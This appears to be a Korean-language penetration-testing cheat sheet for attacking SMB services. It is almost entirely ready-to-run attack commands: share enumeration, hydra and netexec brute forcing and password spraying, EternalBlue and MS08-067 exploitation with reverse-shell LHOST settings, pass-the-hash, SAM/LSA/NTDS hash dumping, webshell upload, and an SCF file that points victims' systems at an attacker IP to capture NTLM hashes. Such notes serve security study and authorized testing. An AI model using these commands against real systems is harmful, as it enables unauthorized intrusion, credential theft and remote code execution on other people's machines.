# SMB

# SMB (139 / 445)

Windows 파일 공유 프로토콜. 익명 접근, 자격증명 브루트포스, 취약점(EternalBlue 등), 해시 릴레이가 주요 공격 벡터.

---

## 1. 열거

```bash
# nmap 스크립트
nmap -p 445 --script=smb-enum-users,smb-enum-shares,smb-os-discovery,smb-security-mode <IP>
nmap -p 139,445 --script="smb-vuln*" <IP>
nmap -p 445 --script=smb2-security-mode <IP>    # SMB signing 확인

# 버전 탐지
nmap -sV -p 139,445 <IP>

# SMB dialect 확인
nmap -p 445 --script=smb-protocols <IP>
```

---

## 2. 공유 열거 (null session / 익명)

```bash
# smbclient — 공유 목록
smbclient -L //<IP> -N           # null session
smbclient -L //<IP> -U ""        # 빈 사용자
smbclient -L //<IP> -U "guest%"  # guest

# smbmap — 더 자세한 권한 정보
smbmap -H <IP>                   # null session
smbmap -H <IP> -u '' -p ''
smbmap -H <IP> -u 'guest' -p ''
smbmap -H <IP> -u 'user' -p 'password'

# netexec
nxc smb <IP>
nxc smb <IP> -u '' -p '' --shares
nxc smb <IP> -u 'guest' -p '' --shares
nxc smb <IP> -u user -p 'password' --shares

# enum4linux
enum4linux -a <IP>
enum4linux-ng -A <IP> # enum4linux의 업그레이드 버전 

# rpcclient (null session - 사용자와 비밀번호를 둘 다 빈 문자열로 넣어 실행)
rpcclient -U "" -N <IP>
rpcclient> enumdomusers
rpcclient> enumdomgroups
rpcclient> enumshares
rpcclient> querydominfo
```

---

## 3. 공유 접근

```bash
# smbclient로 공유 접근
smbclient //<IP>/share -N              # null session
smbclient //<IP>/share -U user
smbclient //<IP>/share -U 'user%password'

# 공유 내 명령어
smb: \> ls
smb: \> ls -la
smb: \> cd folder
smb: \> get file.txt          # 다운로드
smb: \> mget *                # 전체 다운로드
smb: \> put shell.php         # 업로드
smb: \> prompt off            # 다중 작업 시 확인 없이
smb: \> recurse ON            # 재귀 탐색
smb: \> mget *                # 재귀 전체 다운로드

# 전체 다운로드 (명령줄)
smbclient //<IP>/share -N -c "prompt off; recurse ON; mget *"

# smbmap으로 다운로드
smbmap -H <IP> -u user -p 'password' -R share --download 'share\path\file.txt'
```

---

## 3-1. 크리덴셔 헌팅 — spider_plus로 자동 재귀 탐색

공유가 큰 경우 `mget *`로 전체 다운로드하기보다, 먼저 가벼게 전체 파일 목록만 훑어서 수상한 파일만 골라내는 게 효율적이다. spider_plus는 이 목록화 작업을 자동으로 해서 JSON으로 만들어준다.

```bash
# 특정 공유 하나만 재귀 스캔
nxc smb <IP> -u <user> -p '<pass>' -M spider_plus --share '<공유명>'

# 모든 공유 전체 스캔
nxc smb <IP> -u <user> -p '<pass>' -M spider_plus

# 결과 저장 위치 (기본값)
# ~/.nxc/modules/nxc_spider_plus/<IP>.json
cat ~/.nxc/modules/nxc_spider_plus/<IP>.json
```

결과 JSON에서 경로/파일명을 보고 수상한 것만 골라 `smbclient`로 개별 다운로드:

```bash
smbclient -U <user> '//<IP>/<공유명>' -c 'cd <경로>; get "<파일명>"'
```

### 찾아야 할 파일 패턴 (이름만 보고도 수상한 것)

```
*backup*.ps1, *backup*.sh, *deploy*.*   -> 배포/백업 스크립트, 크리덴셔 하드코딩된 경우가 많음 (실제 사례: SQL Express Backup.ps1)
*.vbs, *.bat, *.ps1                    -> SYSVOL/NETLOGON의 로그온 스크립트, 평문 크리덴셔 자주 발견 (실제 사례: adum.vbs)
web.config, .env, database.yml         -> 웹앱 설정파일, DB 접속정보 평문 포함 흔함
unattend.xml, sysprep.xml              -> 윈도우 무인설치 설정, AutoLogon 평문 비번 포함 (07_레지스트리자격증명 참고)
Registry.xml, Groups.xml               -> GPP cpassword (08_GPP_cPassword_Description헌팅 참고)
*.kdbx                                 -> KeePass 비밀번호 DB (08_비밀번호관리자 참고)
```

---

## 4. 브루트포스

```bash
# hydra
hydra -l administrator -P /usr/share/wordlists/rockyou.txt smb://<IP>
hydra -L users.txt -P passwords.txt smb://<IP>

# 트러블 슈팅 - invalid reply from target
원인:
- 비밀번호 실패가 아니라 Hydra의 smb 모듈이 서버 응답을 처리하지 못한 오류
- smb-protocols 결과에 SMB1(NT LM 0.12)이 없고 SMB2/3만 있다면, Hydra의 smb:// 대신 smb2://<IP>를 사용한다.

nmap -p445 --script smb-protocols <IP>

PORT    STATE SERVICE
445/tcp open  microsoft-ds

Host script results:
| smb-protocols:
|   dialects:
|     2.0.2
|     2.1
|     3.0
|     3.0.2
|_    3.1.1


____________________________________________________________________________/

# netexec - hydra가 SMBv1 인증 지원을 안해줄 경우 nxc로도 가능
nxc smb <IP> -u users.txt -p passwords.txt --continue-on-success
nxc smb <IP> -u admin -p passwords.txt
# txt 파일의 문자 인코딩 생길 경우 (UnicodeDecodeError: Could not decode password file. Make sure the file only contains UTF-8 characters.)
nxc smb <IP> -u <Username> \
  -p /usr/share/wordlists/rockyou.txt \
  --ignore-pw-decoding

# medusa
medusa -h <IP> -u admin -P rockyou.txt -M smbnt

# 패스워드 스프레잉
nxc smb <IP> -u users.txt -p '<비밀번호>' --continue-on-success

# 패스워드 스터핑
hydra -C user_pass.list smb://<IP> # 위와 같이 smb2 옵션 사용 가능

```
### 로컬 계정과 도메인 계정 인증  

로컬 계정은 대상 컴퓨터가 관리하고, 도메인 계정은 도메인에서 관리한다. 같은 사용자 이름이라도 소속이 다르면 별개의 계정이므로 인증할 소속을 구분해야 한다.

```bash
# 인증 전 서버 이름과 도메인 정보 확인
nxc smb <IP>

# 서버가 알려준 도메인 정보를 기본값으로 사용
nxc smb <IP> -u <USER> -p '<PASSWORD>'

# 대상 컴퓨터의 로컬 계정으로 인증
nxc smb <IP> -u <USER> -p '<PASSWORD>' --local-auth

# 지정한 도메인의 계정으로 인증
nxc smb <IP> -u <USER> -p '<PASSWORD>' -d <DOMAIN>
```

`nxc smb <IP>` 출력에서 `name:`은 서버 이름이고 `domain:`은 서버가 알려준 도메인 정보다.   
`domain:`에 도메인 이름이 보이면 도메인 환경인지 확인하고, 비어 있거나 `WORKGROUP`이면 로컬 인증부터 고려한다.  
이 출력만으로 특정 사용자의 계정 소속까지 확정할 수는 없다. `Null Auth:True`는 익명 접속 가능 여부이며 계정 소속을 뜻하지 않는다.   

계정을 어디서 얻었는지 확인해 인증 방식을 선택한다. 소속을 알 수 없다면 한 방식의 결과를 확인한 뒤 다른 방식으로 재시도한다. 비밀번호 목록 전체를 무조건 두 번 시도하지 않는다. `--local-auth`는 권한 상승 옵션이 아니다.

---

## 5. EternalBlue — MS17-010 (CVE-2017-0144)

MS17-010은 SMBv1의 여러 취약점을 수정한 보안 공지며 EternalBlue는 그중 CVE-2017-0144와 관련된다. 
Windows 10과 Windows Server 2016도 영향 대상에 포함되므로 OS 이름만으로 판단하지 말고 SMBv1 사용 여부와 패치 상태를 확인한다.  

```bash
# 탐지
nmap -p 445 --script=smb-vuln-ms17-010 <IP>

# Metasploit으로 MS17-010 검사
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS <IP>
run

# Metasploit — EternalBlue 모듈
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <IP>
set LHOST <칼리IP>
set LPORT 4444
exploit

# 다른 MS17-010 모듈 후보 — 사용 가능한 named pipe 등 조건 확인
use exploit/windows/smb/ms17_010_psexec
set RHOSTS <IP>
set LHOST <칼리IP>
show options
check
exploit

# 수동 (AutoBlue)
git clone https://github.com/3ndG4me/AutoBlue-MS17-010
cd AutoBlue-MS17-010
python eternal_checker.py <IP>          # 취약 여부 확인
python zzz_exploit.py <IP>              # 익스플로잇

# checker만
python3 scanner.py <IP>
```

`exploit/windows/smb/psexec`는 관리자 자격증명을 사용하는 원격 실행 모듈이다. `exploit/windows/smb/ms17_010_psexec`는 MS17-010 취약점과 named pipe 등의 조건을 이용한다. 이름이 비슷해도 같은 모듈이 아니다.

---

## 6. MS08-067 (CVE-2008-4250)

Windows XP, 2003에서 발생하는 원격 코드 실행 취약점.

```bash
# 탐지
nmap -p 445 --script=smb-vuln-ms08-067 <IP>

# Metasploit
use exploit/windows/smb/ms08_067_netapi
set RHOSTS <IP>
set LHOST <칼리IP>
exploit
```

---

## 7. Pass-the-Hash (PtH)

```bash
# smbclient
smbclient //<IP>/share -U administrator --pw-nt-hash <NTLM_HASH>

# netexec
nxc smb <IP> -u administrator -H <NTLM>
nxc smb <서브넷>/24 -u administrator -H <NTLM> --local-auth --continue-on-success

# impacket
impacket-psexec -hashes :<NTLM> administrator@<IP>
impacket-smbexec -hashes :<NTLM> administrator@<IP>
```

---

## 8. 해시 덤프 (관리자 권한)

```bash
# netexec
nxc smb <IP> -u admin -p 'Password!' --sam
nxc smb <IP> -u admin -p 'Password!' --lsa
nxc smb <IP> -u admin -p 'Password!' --ntds    # DC에서만

# impacket
impacket-secretsdump admin:'Password!'@<IP>
impacket-secretsdump -hashes :<NTLM> admin@<IP>
```

---

## 9. 공유에 파일 쓰기 가능할 때

```bash
# 웹 루트가 SMB 공유로 열려있으면 웹쉘 업로드
smbclient //<IP>/wwwroot -U user
smb: \> put shell.php
# → http://<IP>/shell.php 접근

# SCF/LNK 파일로 해시 캡처 (Responder 연계)
cat > @shell.scf << 'EOF'
[Shell]
Command=2
IconFile=\\<칼리IP>\share\icon.ico
[Taskbar]
Command=ToggleDesktop
EOF
# 피해자가 공유 탐색 시 칼리로 NTLMv2 해시 전송
```

---

## 팁

- 공유 접근 후 반드시 전체 파일 목록 확인 (`recurse ON; mget *`)
- `IPC$` 공유는 원격 프로시저 호출용 (직접 파일 없음)
- SMB Signing 비활성화 → Relay 공격 가능
- Windows 10+에서는 기본적으로 guest 접근 비활성화
